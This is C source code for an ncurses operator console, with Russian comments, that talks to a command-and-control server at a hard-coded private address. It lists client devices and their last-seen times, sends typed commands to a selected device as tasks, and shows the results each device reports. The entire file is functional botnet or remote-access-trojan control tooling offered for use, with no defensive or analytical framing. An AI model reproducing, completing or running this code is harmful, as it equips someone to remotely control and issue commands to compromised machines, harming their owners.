#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <stdint.h>
#include <inttypes.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <ncurses.h>

#define MAX_CLIENTS 1024

/*
 * Устанавливает TCP соединение с C2 сервером
 * c2_ip адрес C2 сервера
 * c2_port порт C2 сервера
 * Возвращает дескриптор соединения или -1 при ошибке
 */
int create_c2_connection(struct in_addr c2_ip, uint16_t c2_port) {

	int fd = socket(AF_INET, SOCK_STREAM, 0);
	if (fd < 0) {
		return -1;
	}

	struct sockaddr_in destination = {0};
	destination.sin_family = AF_INET;
	destination.sin_addr = c2_ip;
	destination.sin_port = htons(c2_port);
	if (connect(fd, (struct sockaddr *)&destination, sizeof(destination)) < 0) {
		close(fd);
		return -1;
	}

	return fd;

}

/*
 * Отправляет HTTP запрос C2 серверу
 * connection_fd соединение
 * method метод запроса
 * path путь запроса
 * request_body тело запроса или NULL
 * request_body_length размер тела запроса
 */
void send_http_request(int connection_fd, const char *method, const char *path, const unsigned char *request_body, size_t request_body_length) {

	char headers[256];
	int headers_length = sprintf(headers, "%s %s HTTP/1.1\r\nHost: c2\r\nContent-Type: text/plain\r\nContent-Length: %zu\r\nConnection: close\r\n\r\n", method, path, request_body_length);
	send(connection_fd, headers, (size_t)headers_length, 0);
	if (request_body_length > 0) {
		send(connection_fd, request_body, request_body_length, 0);
	}

}

/*
 * Принимает полный HTTP ответ C2 сервера
 * connection_fd соединение
 * response_body_length сюда записывается размер тела ответа
 * Читаются заголовки до их конца, затем ровно Content-Length байт тела
 * Возвращает буфер с телом ответа или NULL при ошибке
 */
unsigned char *receive_http_response(int connection_fd, size_t *response_body_length) {

	size_t capacity = 4096;
	size_t response_length = 0;
	unsigned char *response = malloc(capacity);
	ssize_t header_end = -1;
	while (header_end < 0) {
		if (response_length == capacity) {
			capacity *= 2;
			response = realloc(response, capacity);
		}
		ssize_t received_length = recv(connection_fd, response + response_length, capacity - response_length, 0);
		if (received_length <= 0) {
			free(response);
			return NULL;
		}
		response_length += (size_t)received_length;
		for (size_t i = 0; i + 4 <= response_length; i++) {
			if (response[i] == '\r' && response[i + 1] == '\n' && response[i + 2] == '\r' && response[i + 3] == '\n') {
				header_end = (ssize_t)i;
				break;
			}
		}
	}

	size_t header_length = (size_t)header_end + 4;
	size_t content_length = 0;
	char *content_length_header = strstr((const char *)response, "Content-Length:");
	if (content_length_header != NULL) {
		content_length = (size_t)strtol(content_length_header + 15, NULL, 10);
	}

	while (response_length < header_length + content_length) {
		if (response_length == capacity) {
			capacity *= 2;
			response = realloc(response, capacity);
		}
		ssize_t received_length = recv(connection_fd, response + response_length, capacity - response_length, 0);
		if (received_length <= 0) {
			free(response);
			return NULL;
		}
		response_length += (size_t)received_length;
	}

	unsigned char *response_body = malloc(content_length + 1);
	memcpy(response_body, response + header_length, content_length);
	response_body[content_length] = 0;
	free(response);
	*response_body_length = content_length;
	return response_body;

}

/*
 * Запрашивает список клиентов GET /clients
 * c2_ip адрес C2 сервера
 * c2_port порт C2 сервера
 * response_body_length сюда записывается размер ответа
 * Возвращает буфер со строкой на каждого клиента или NULL при ошибке соединения
 */
unsigned char *list_clients(struct in_addr c2_ip, uint16_t c2_port, size_t *response_body_length) {

	int connection_fd = create_c2_connection(c2_ip, c2_port);
	if (connection_fd < 0) {
		*response_body_length = 0;
		return NULL;
	}

	send_http_request(connection_fd, "GET", "/clients", NULL, 0);
	unsigned char *response_body = receive_http_response(connection_fd, response_body_length);
	close(connection_fd);
	return response_body;

}

/*
 * Ставит команду клиенту POST /clients/<device_id>/task
 * c2_ip адрес C2 сервера
 * c2_port порт C2 сервера
 * device_id клиент
 * command команда
 * command_length размер команды
 * response_body_length сюда записывается размер ответа
 * Возвращает буфер с ответом или NULL при ошибке соединения
 */
unsigned char *create_task(struct in_addr c2_ip, uint16_t c2_port, uint64_t device_id, const unsigned char *command, size_t command_length, size_t *response_body_length) {

	char path[64];
	sprintf(path, "/clients/%016" PRIx64 "/task", device_id);

	int connection_fd = create_c2_connection(c2_ip, c2_port);
	if (connection_fd < 0) {
		*response_body_length = 0;
		return NULL;
	}

	send_http_request(connection_fd, "POST", path, command, command_length);
	unsigned char *response_body = receive_http_response(connection_fd, response_body_length);
	close(connection_fd);
	return response_body;

}

/*
 * Запрашивает результаты клиента GET /clients/<device_id>/results
 * c2_ip адрес C2 сервера
 * c2_port порт C2 сервера
 * device_id клиент
 * response_body_length сюда записывается размер ответа
 * Возвращает буфер с результатами или NULL при ошибке соединения
 */
unsigned char *list_task_results(struct in_addr c2_ip, uint16_t c2_port, uint64_t device_id, size_t *response_body_length) {

	char path[64];
	sprintf(path, "/clients/%016" PRIx64 "/results", device_id);

	int connection_fd = create_c2_connection(c2_ip, c2_port);
	if (connection_fd < 0) {
		*response_body_length = 0;
		return NULL;
	}

	send_http_request(connection_fd, "GET", path, NULL, 0);
	unsigned char *response_body = receive_http_response(connection_fd, response_body_length);
	close(connection_fd);
	return response_body;

}

struct ClientEntry {
	uint64_t device_id;
	long last_seen;
	long seconds_since_last_seen;
};

/*
 * Разбирает ответ /clients в массив записей о клиентах
 * response_body ответ C2 сервера
 * response_body_length размер ответа
 * clients массив записей
 * maximum_clients ёмкость массива
 * Каждая строка вида "device_id last_seen seconds" разбирается sscanf
 * Возвращает число разобранных клиентов
 */
size_t parse_clients(const unsigned char *response_body, size_t response_body_length, struct ClientEntry *clients, size_t maximum_clients) {

	size_t client_count = 0;
	size_t position = 0;

	while (position < response_body_length && client_count < maximum_clients) {

		size_t line_start = position;
		while (position < response_body_length && response_body[position] != '\n') {
			position++;
		}

		char line[128];
		size_t line_length = position - line_start;
		if (line_length > sizeof(line) - 1) {
			line_length = sizeof(line) - 1;
		}
		memcpy(line, response_body + line_start, line_length);
		line[line_length] = 0;
		if (position < response_body_length) {
			position++;
		}

		struct ClientEntry entry;
		if (sscanf(line, "%" SCNx64 " %ld %ld", &entry.device_id, &entry.last_seen, &entry.seconds_since_last_seen) == 3) {
			clients[client_count] = entry;
			client_count++;
		}
	}

	return client_count;

}

/*
 * Рисует результаты в заданную область экрана
 * results текст результатов
 * results_length размер текста
 * start_row первая строка области
 * end_row последняя строка области
 * screen_columns ширина экрана
 */
void draw_results(const unsigned char *results, size_t results_length, int start_row, int end_row, int screen_columns) {

	const char *text = (const char *)results;
	int characters_per_line = screen_columns - 1;
	if (characters_per_line < 1) {
		return;
	}

	int total_lines = 0;
	for (size_t i = 0; i < results_length; i++) {
		if (text[i] == '\n') {
			total_lines++;
		}
	}
	if (results_length > 0 && text[results_length - 1] != '\n') {
		total_lines++;
	}

	int lines_to_skip = total_lines - (end_row - start_row + 1);
	if (lines_to_skip < 0) {
		lines_to_skip = 0;
	}

	size_t position = 0;
	while (lines_to_skip > 0 && position < results_length) {
		while (position < results_length && text[position] != '\n') {
			position++;
		}
		position++;
		lines_to_skip--;
	}

	int row = start_row;
	while (row <= end_row && position < results_length) {
		size_t line_end = position;
		while (line_end < results_length && text[line_end] != '\n') {
			line_end++;
		}
		int characters_to_print = (int)(line_end - position);
		if (characters_to_print > characters_per_line) {
			characters_to_print = characters_per_line;
		}
		if (characters_to_print > 0) {
			mvprintw(row, 0, "%.*s", characters_to_print, text + position);
		}
		position = line_end + 1;
		row++;
	}

}

/*
 * Рисует весь экран TUI
 * clients список клиентов
 * client_count число клиентов
 * selected_client выбранный клиент
 * first_visible_client первый отображаемый клиент
 * input_command введённая команда
 * results результаты выбранного клиента
 * results_length размер результатов
 * c2_unreachable признак недоступности C2 сервера
 */
void draw_screen(const struct ClientEntry *clients, size_t client_count, size_t selected_client, size_t *first_visible_client, const char *input_command, const unsigned char *results, size_t results_length, int c2_unreachable) {

	int screen_rows = 0;
	int screen_columns = 0;
	getmaxyx(stdscr, screen_rows, screen_columns);

	erase();

	if (c2_unreachable) {
		mvprintw(0, 0, "clients (%zu) - c2 unreachable:", client_count);
	} else {
		mvprintw(0, 0, "clients (%zu):", client_count);
	}

	int client_area_rows = screen_rows / 2;
	if (client_area_rows < 1) {
		client_area_rows = 1;
	}
	size_t visible_clients = client_count;
	if (visible_clients > (size_t)client_area_rows) {
		visible_clients = (size_t)client_area_rows;
	}
	if (visible_clients < client_count && *first_visible_client + visible_clients > client_count) {
		*first_visible_client = client_count - visible_clients;
	}
	if (*first_visible_client > client_count) {
		*first_visible_client = client_count;
	}
	if (visible_clients > 0) {
		if (selected_client < *first_visible_client) {
			*first_visible_client = selected_client;
		}
		if (selected_client >= *first_visible_client + visible_clients) {
			*first_visible_client = selected_client + 1 - visible_clients;
		}
	}

	for (size_t i = 0; i < visible_clients; i++) {
		size_t client_index = *first_visible_client + i;
		if (client_index == selected_client) {
			attron(A_REVERSE);
		}
		mvprintw(1 + (int)i, 0, "%016" PRIx64 "  %lds ago", clients[client_index].device_id, clients[client_index].seconds_since_last_seen);
		if (client_index == selected_client) {
			attroff(A_REVERSE);
		}
	}

	int results_header_row = 2 + (int)visible_clients;
	if (client_count > 0) {
		mvprintw(results_header_row, 0, "results of %016" PRIx64 ":", clients[selected_client].device_id);
	} else {
		mvprintw(results_header_row, 0, "results:");
	}

	int results_start_row = results_header_row + 1;
	int results_end_row = screen_rows - 3;
	if (results_start_row <= results_end_row && results != NULL) {
		draw_results(results, results_length, results_start_row, results_end_row, screen_columns);
	}

	int command_columns = screen_columns - 6;
	if (command_columns < 0) {
		command_columns = 0;
	}
	mvprintw(screen_rows - 2, 0, "cmd> %.*s", command_columns, input_command);
	mvprintw(screen_rows - 1, 0, "up/down: select client, enter: send command, ctrl-c: quit");

	refresh();

}

/*
 * Главный цикл TUI
 * c2_ip адрес C2 сервера
 * c2_port порт C2 сервера
 * Каждые 3 секунды обновляются список клиентов и результаты выбранного
 * Введённая строка на нажатие Enter отправляется командой выбранному клиенту
 * Стрелки меняют выбор клиента, Ctrl-C завершает работу
 */
int run_tui(struct in_addr c2_ip, uint16_t c2_port) {

	initscr();
	raw();
	noecho();
	keypad(stdscr, TRUE);
	timeout(3000);
	curs_set(0);

	struct ClientEntry clients[MAX_CLIENTS];
	size_t client_count = 0;
	size_t selected_client = 0;
	size_t first_visible_client = 0;
	char input_command[1024] = {0};
	unsigned char *results = NULL;
	size_t results_length = 0;
	int c2_unreachable = 0;
	int refresh_needed = 1;
	int running = 1;

	while (running) {

		if (refresh_needed) {

			refresh_needed = 0;
			size_t response_body_length = 0;
			unsigned char *response_body = list_clients(c2_ip, c2_port, &response_body_length);
			if (response_body == NULL) {
				c2_unreachable = 1;
			} else {
				c2_unreachable = 0;
				client_count = parse_clients(response_body, response_body_length, clients, MAX_CLIENTS);
				free(response_body);
			}

			if (selected_client >= client_count) {
				selected_client = client_count > 0 ? client_count - 1 : 0;
				first_visible_client = 0;
			}

			free(results);
			results = NULL;
			results_length = 0;
			if (client_count > 0) {
				results = list_task_results(c2_ip, c2_port, clients[selected_client].device_id, &results_length);
			}
		}

		draw_screen(clients, client_count, selected_client, &first_visible_client, input_command, results, results_length, c2_unreachable);

		int key = getch();
		if (key == 3) {
			running = 0;
		}
		else if (key == KEY_UP) {
			if (selected_client > 0) {
				selected_client--;
			}
			refresh_needed = 1;
		}
		else if (key == KEY_DOWN) {
			if (selected_client + 1 < client_count) {
				selected_client++;
			}
			refresh_needed = 1;
		}
		else if (key == KEY_BACKSPACE || key == 127 || key == 8) {
			size_t command_length = strlen(input_command);
			if (command_length > 0) {
				input_command[command_length - 1] = 0;
			}
		}
		else if (key == '\n' || key == '\r' || key == KEY_ENTER) {
			if (client_count > 0 && input_command[0] != 0) {
				size_t response_body_length = 0;
				unsigned char *response_body = create_task(c2_ip, c2_port, clients[selected_client].device_id, (const unsigned char *)input_command, strlen(input_command), &response_body_length);
				if (response_body == NULL) {
					c2_unreachable = 1;
				} else {
					c2_unreachable = 0;
					free(response_body);
				}
				input_command[0] = 0;
			}
			else if (input_command[0] == 0) {
				refresh_needed = 1;
			}
		}
		else if (key >= 32 && key < 127) {
			size_t command_length = strlen(input_command);
			if (command_length + 1 < sizeof(input_command)) {
				input_command[command_length] = (char)key;
				input_command[command_length + 1] = 0;
			}
		}

		if (key == ERR) {
			refresh_needed = 1;
		}
	}

	free(results);
	endwin();

	return 0;

}

/*
 * Точка входа оператора, задаёт адрес C2 сервера и запускает TUI
 * Возвращает код завершения run_tui
 */
int main() {

	struct in_addr c2_ip;
	inet_pton(AF_INET, "192.168.67.20", &c2_ip);

	return run_tui(c2_ip, 8080);

}
